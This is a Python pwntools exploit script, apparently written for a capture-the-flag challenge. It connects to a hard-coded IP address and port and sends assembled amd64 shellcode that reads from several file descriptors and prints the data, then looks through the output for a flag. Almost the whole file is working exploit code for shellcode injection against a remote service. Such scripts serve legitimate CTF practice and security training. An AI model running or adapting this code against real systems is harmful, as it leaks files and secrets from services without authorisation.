#!/usr/bin/env python3
# exploit_fixed.py
# Robust pwn exploit wrapper — tries multiple FDs and tolerates small protocol differences
import sys
import time
from pwn import *

# Config
HOST = '34.252.33.37'
PORT = 32335
CONNECT_TIMEOUT = 6
RECV_TIMEOUT = 4
TRY_FDS = [3, 4, 5, 6]   # try multiple possible flag FDs

context.update(arch='amd64', os='linux')
context.log_level = 'info'

# Build a parameterized shellcode builder that reads from fd into rsp and writes result
def make_shellcode(fd):
    # read(fd, rsp, 0x100); mov rdx, rax; write(1, rsp, rdx)
    sc = asm(f"""
        xor rax, rax
        mov rdi, {fd}
        mov rsi, rsp
        mov rdx, 0x100
        syscall
        mov rdx, rax      /* rdx = bytes_read */
        mov rax, 1
        mov rdi, 1
        syscall
        /* exit cleanly */
        mov rax, 60
        xor rdi, rdi
        syscall
    """)
    return sc

def try_send(shellcode, note=""):
    print(f"[+] Trying (note={note}) shellcode len={len(shellcode)}")
    try:
        p = remote(HOST, PORT, timeout=CONNECT_TIMEOUT)
    except Exception as e:
        print(f"[!] Connection failed: {e}")
        return None, str(e)

    # attempt to read until prompt (non-blocking-ish)
    try:
        banner = p.recvuntil(b"Send your shellcode:", timeout=2)
        print("[+] Got prompt:", banner.decode('latin-1', errors='ignore')[:200])
    except EOFError:
        print("[*] recvuntil EOF (service closed early)")
    except Exception as e:
        print(f"[*] recvuntil timeout/other: {e} — will send anyway")

    # send shellcode raw
    try:
        p.send(shellcode)
    except Exception as e:
        print("[!] send failed:", e)
        try:
            p.close()
        except:
            pass
        return None, str(e)

    # wait a bit for the server to execute and respond
    try:
        data = p.recvall(timeout=RECV_TIMEOUT)
    except Exception as e:
        # maybe server closes or times out — try to grab remaining
        try:
            data = p.recv(timeout=1)
        except Exception:
            data = b''
    finally:
        try:
            p.close()
        except:
            pass

    return data, None

def main():
    print("[*] Starting exploit attempts to %s:%d" % (HOST, PORT))
    results = []
    for fd in TRY_FDS:
        sc = make_shellcode(fd)
        data, err = try_send(sc, note=f"fd={fd}")
        if err:
            print(f"[!] fd={fd} attempt had error: {err}")
            continue
        if data:
            print(f"[+] Received {len(data)} bytes for fd={fd}:")
            # print printable chunk and a hexdump tail
            try:
                text = data.decode('utf-8', errors='ignore')
                print("---- BEGIN OUTPUT ----")
                print(text)
                print("----  END OUTPUT  ----")
            except Exception:
                print(data[:200].hex())
            # store and stop if looks like a FLAG
            if b"FLAG" in data or b"flag" in data or b"CTF" in data or b"{" in data:
                print("[!!] Likely flag found for fd=", fd)
                results.append((fd, data))
                break
            else:
                print("[*] No obvious flag marker found for fd=", fd)
                results.append((fd, data))
        else:
            print(f"[-] No data returned for fd={fd}")

    if not results:
        print("[!] No responses collected. Possible causes:")
        print("    - Service requires additional framing/length before shellcode")
        print("    - Service expects newline-terminated input or specific syscall sequence")
        print("    - Outbound network blocked / connection refused / wrong host:port")
        print("    - The flag FD is not among tried ones")
        print("\nTry running with increased timeouts or inspect server behavior (banner).")
    else:
        print("[*] Attempts finished. Check above outputs for flags.")

if __name__ == '__main__':
    main()
